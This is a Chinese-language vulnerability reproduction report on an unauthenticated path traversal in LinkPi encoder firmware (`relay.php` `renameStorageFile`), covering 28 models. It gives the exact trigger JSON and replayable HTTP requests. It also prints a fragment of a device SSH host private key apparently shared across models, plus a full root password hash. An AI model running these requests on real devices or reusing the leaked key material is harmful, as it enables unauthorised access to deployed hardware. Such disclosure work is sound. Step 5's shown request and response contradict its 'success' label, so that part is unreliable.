# VULN-relay-renamestorage-oldname-traversal —— LinkPi 20260930 多机型（28/28 机型 PASS，一 ID 一根因）：`/link/relay.php` → `Link\Ctx\Root::renameStorageFile` 未认证 `oldName` 路径穿越（任意文件移入 `/root/usb` → `/files/` 未认证读回，泄露设备 SSH 主机私钥）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（28/28，均 PASS）**：ahd01, c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-relay-renamestorage-oldname-traversal.py`、`evidence/VULN-relay-renamestorage-oldname-traversal.pcap` 取自该机型
- **证据**：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`（102 帧，sha256 `b17a8d038970d0d1cb3fe3da26510b09f516542b3463491f97c9a4cab93eb7f0`，nonce `RV-b35eb5be6671ac307ec92cae`）；`poc/VULN-relay-renamestorage-oldname-traversal.py`
- **估计严重度**：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N）

## 受影响机型与逐机型证据（28/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | ahd01 | HI3516CV610 | PASS | 2026-12-20T02:32:30Z | 102 | GET /files/rn_63def5f0.shadow -> 'root:$6$aZFeMWUC0PT6ab3A$HHDP3XN4YYxN8sC2g6Xdt9gGq51iDBkyBVk'; root:$6$aZFeMWUC0PT6ab3A$HHDP3XN4YYxN8sC2g6Xdt9gGq51iDBkyBVkSAd6auV1Yal8McVnn76Vb6cVaPpJQ1u.QWBOA019NUeqMalnem1:1:0:99999:7::: |
| 2 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:37:43Z | 102 | GET /files/rn_b5e0e01b.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 3 | dec2 | SS626V100 | PASS | 2026-12-20T03:32:59Z | 102 | GET /files/rn_86d55f57.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 4 | dp01 | SS524V100 | PASS | 2026-12-20T02:45:06Z | 102 | GET /files/rn_fc31d5e7.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 5 | enc1 | HI3520DV400 | PASS | 2026-12-20T02:32:30Z | 102 | GET /files/rn_bb19b66d.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 6 | enc1pro | SS928V100 | PASS | 2026-12-20T03:15:42Z | 102 | GET /files/rn_48236449.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 7 | enc1v2 | HI3520DV400 | PASS | 2026-12-20T02:32:30Z | 102 | GET /files/rn_eee22da1.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 8 | enc1v3 | SS524V100 | PASS | 2026-12-20T02:32:30Z | 102 | GET /files/rn_bcdd0294.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 9 | enc2 | HI3531DV100 | PASS | 2026-12-20T02:32:30Z | 102 | GET /files/rn_902dfb88.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA3+zAQM59PJyh'; -----BEGIN RSA PRIVATE KEY----- |
| 10 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T02:32:30Z | 102 | GET /files/rn_59aca052.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 11 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:46Z | 102 | GET /files/rn_b6bb6936.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 12 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 102 | GET /files/rn_272f9bf2.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 13 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T03:44:47Z | 102 | GET /files/rn_e01b82f2.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 14 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T02:51:45Z | 102 | GET /files/rn_7263a387.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 15 | enc4s | SS524V100 | PASS | 2026-12-20T02:30:01Z | 102 | GET /files/rn_de1c6210.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 16 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 102 | GET /files/rn_b55da92e.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 17 | enc5 | HI3531DV100 | PASS | 2026-12-20T02:32:31Z | 102 | GET /files/rn_1496d70d.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA3+zAQM59PJyh'; -----BEGIN RSA PRIVATE KEY----- |
| 18 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 102 | GET /files/rn_0f6da294.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 19 | enc8 | SS528V100 | PASS | 2026-12-20T02:56:00Z | 102 | GET /files/rn_92b5e3ab.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 20 | enc9 | HI3531DV100 | PASS | 2026-12-20T02:20:16Z | 102 | GET /files/rn_376e8ecf.key -> '-----BEGIN RSA PRIVATE KEY----- ...' (Root::renameStorageFile oldName traversal) |
| 21 | encs1 | SS524V100 | PASS | 2026-12-20T02:32:32Z | 102 | GET /files/rn_2134594a.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; oldName traversal moved /usr/local/etc/ssh_host_rsa_key into /root/usb; /files/ autoindex lists it |
| 22 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:56Z | 102 | GET /files/rn_eb8b3ac8.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 23 | encsh | HI3521DV100 | PASS | 2026-12-20T02:32:30Z | 102 | GET /files/rn_49c676b3.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 24 | encshv2 | SS524V100 | PASS | 2026-12-20T02:42:34Z | 102 | GET /files/rn_7f28ed30.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 25 | mini | HI3516CV610 | PASS | 2026-12-20T02:32:30Z | 102 | GET /files/rn_27b9a36d.shadow -> 'root:$6$aZFeMWUC0PT6ab3A$HHDP3XN4YYxN8sC2g6Xdt9gGq51iDBkyBVk'; root:$6$aZFeMWUC0PT6ab3A$HHDP3XN4YYxN8sC2g6Xdt9gGq51iDBkyBVkSAd6auV1Yal8McVnn76Vb6cVaPpJQ1u.QWBOA019NUeqMalnem1:1:0:99999:7::: |
| 26 | rec1 | SS524V100 | PASS | 2026-12-20T02:44:29Z | 102 | GET /files/rn_37a7bdda.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 27 | uvc2 | SS524V100 | PASS | 2026-12-20T02:40:58Z | 102 | GET /files/rn_caa85fd1.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |
| 28 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 102 | GET /files/rn_5eff7740.key -> '-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'; -----BEGIN RSA PRIVATE KEY----- |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Root::renameStorageFile()`（与 ENC1/ENC1V3/ENC4S webflex 字节一致）
- 根因：
  - `/link/relay.php` 未 include `session.php`，未做任何鉴权即把请求派发到任意 `Link\Ctx\*` 方法。
  - `Root::renameStorageFile()` 对 `dir` 走 `resolveUsbPath()`（拒绝 `..`）、对 `newName` 检查 `/`、`\\`、`..`，却把 `oldName` 原样拼进 `$dir . '/' . $oldName` 交给 `rename()`。
  - `oldName` 里的 `../../` 逃出 `/root/usb`，`rename()` 以 root（php-fpm `-R`）把任意 root 可读文件搬入 `/root/usb`；nginx 的 `location /files/ { alias /root/usb/; autoindex on; }` 把该目录未认证挂在 80 端口，于是「移动」即「读取」。
- 触发：未认证 `POST /link/relay.php`，JSON `{"url":"root/renameStorageFile","data":{"dir":"","oldName":"../../usr/local/etc/ssh_host_rsa_key","newName":"<probe>.key"}}`
- 可观察现象（实测）：
  - 对照：`dir` 含 `..` → HTTP 200 `{"status":"error","msg":"参数错误"}`；不存在的 `oldName` → `{"status":"error","msg":"文件不存在"}`。
  - 触发：`oldName` 为 `../../usr/local/etc/ssh_host_rsa_key` → HTTP 200 `{"status":"success","msg":"重命名成功"}`。
  - 读回：`GET /files/<probe>.key` → HTTP 200，`-----BEGIN RSA PRIVATE KEY-----` / `MIIEpAIBAAKCAQEAnm7/...`（设备 SSH 主机 RSA 私钥，固件内为 0600 root-only）。
  - `GET /files/` autoindex JSON 列出被搬出的文件；触发前后 `GET /dashboard.php` 均 302（Web 层其余功能不受影响）。
- 证据：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`（102 帧，sha256 `b17a8d038970d0d1cb3fe3da26510b09f516542b3463491f97c9a4cab93eb7f0`）、`poc/VULN-relay-renamestorage-oldname-traversal.py`、本报告
- 估计严重度：8.2（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N）

## 2. 前置条件与边界

- 需要的配置：无（php/nginx 出厂开启；`/root/usb` 由入口脚本/init 创建，nginx `/files/` alias 默认存在）。
- 触发条件：能访问 Web 端口 80；`relay.php` 在 web root 下，nginx `location ~\.php$` 可达。
- 影响边界：读 = 任意 root 可读文件被搬入 `/root/usb` 后经 `/files/<name>` 未认证下载；移 = 原文件离开原位置（`I:L`）；用本方法无法还原。
- 明确不覆盖：仅 ENC2V3（SS528V100）20260930 实测；未枚举可被搬出的全部敏感文件（实证用 SSH 主机私钥）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘/移文件都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-renamestorage-oldname-traversal.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-renamestorage-oldname-traversal \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /files/rn_272f9bf2.key` | 404 | 153 |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 71 | `GET /files/rn_272f9bf2.key` | 200 | 1679 |
| 83 | `GET /files/` | 200 |  |
| 95 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b35eb5be6671ac307ec92cae
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=5b7bd22ab6ce67e9e6d429fe58e6f47a; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /files/<probe>.key` → 404

```http
GET /files/rn_272f9bf2.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b35eb5be6671ac307ec92cae
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：同方法把 `..` 放进 `dir` → `{"status":"error","msg":"参数错误"}`（守卫存在，`oldName` 没有）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 134
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b35eb5be6671ac307ec92cae
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key", "newName": "rn_272f9bf2.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=c94c82e2d346e61d9f089127ef5b5184; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 4 步：对照：不存在的 `oldName` → `文件不存在`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 115
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b35eb5be6671ac307ec92cae
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "no_such_8770c1b9", "newName": "rn_272f9bf2.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=878c934055468bfcad65afb88846f0d2; path=/

{
    "data": "",
    "status": "error",
    "msg": "文件不存在"
}
```

### 第 5 步：触发：未认证 `POST /link/relay.php` `root/renameStorageFile`，`oldName=../../usr/local/etc/ssh_host_rsa_key` → 200 重命名成功（任意文件移入 `/root/usb`）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 134
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b35eb5be6671ac307ec92cae
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "usr/local/etc/ssh_host_rsa_key", "newName": "rn_272f9bf2.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=c94c82e2d346e61d9f089127ef5b5184; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 6 步：读回：`GET /files/<probe>.key` → 200 `-----BEGIN RSA PRIVATE KEY-----`（设备 SSH 主机私钥）

```http
GET /files/rn_272f9bf2.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b35eb5be6671ac307ec92cae
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEAnm7/c99o4B3jN5nzPCVn8+A11+d2zKurCeUIqLRgiqZPxVcJ
JGjwWtbQg69nHG3oZwHGQwqGiboN7EZLkqYEI6VZX9rin62pTHn7O1Zg/QGZqcKN
tN6FlRDFjbOvN2cLG5MIYCjZZwwUCLeHZyOEDZ6A3+OSXscl9TEiJmg+atlB72/S
Z5AGOro7hRpm4N61UYn19vmyaDg7d6IPDjt+lLZ5O5v9zznbJVybeaW5ZnkkZ5ND
R5VG3jf0oplBiOBsFRj1yVjuYyKZ…
```

### 第 7 步：读回：`GET /files/`（autoindex JSON）列出被搬出的文件

```http
GET /files/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b35eb5be6671ac307ec92cae
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"rn_272f9bf2.key", "type":"file", "mtime":"Sun, 23 Jun 2019 02:19:35 GMT", "size":1679 }
]
```

### 第 8 步：对照：触发后 `GET /dashboard.php` → 仍 302（Web 层不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b35eb5be6671ac307ec92cae
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=e243cb41cbc039b69888f0465d5faf0e; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-renamestorage-oldname-traversal.pcap`：**102 帧**；sha256 `b17a8d038970d0d1cb3fe3da26510b09f516542b3463491f97c9a4cab93eb7f0`
- nonce：`RV-b35eb5be6671ac307ec92cae`（MANIFEST 同名；PCAP 原始字节出现 **8** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57889`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /files/rn_272f9bf2.key -> 404 before trigger: HTTP 404` |
| PASS | `control: relay root/renameStorageFile with '..' in dir is rejected: HTTP 200 status='error' msg='参数错误'` |
| PASS | `control: relay root/renameStorageFile with a non-existent oldName is rejected: HTTP 200 status='error' msg='文件不存在'` |
| PASS | `trigger: relay root/renameStorageFile oldName='../../usr/local/etc/ssh_host_rsa_key' -> moved into /root/usb: HTTP 200 body[:120]='{\n    "data": "",\n    "status": "success",\n    "msg": "重命名成功"\n}'` |
| PASS | `readback: GET /files/rn_272f9bf2.key -> 200, RSA private key (device SSH host key): HTTP 200 body[:60]='-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAnm7/c99o4B3j'` |
| PASS | `readback: GET /files/ (autoindex) now lists rn_272f9bf2.key: HTTP 200 probe_in_listing=True` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 未逐个枚举可被搬出的敏感文件清单（实证用 `/usr/local/etc/ssh_host_rsa_key`）。
- 同缺陷在同批其他 LinkPi 机型（ENC9 等）已交付，本轮只登记 ENC2V3（SS528V100）交付。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 厂商固件：LinkPi ENC2V3（SS528V100）20260930（rootfs-enc2v3-20260930.zip）。
- 同源机型 ENC9 20260930 交付里的同缺陷条目 `VULN-relay-renamestorage-oldname-traversal`（对照参考）。
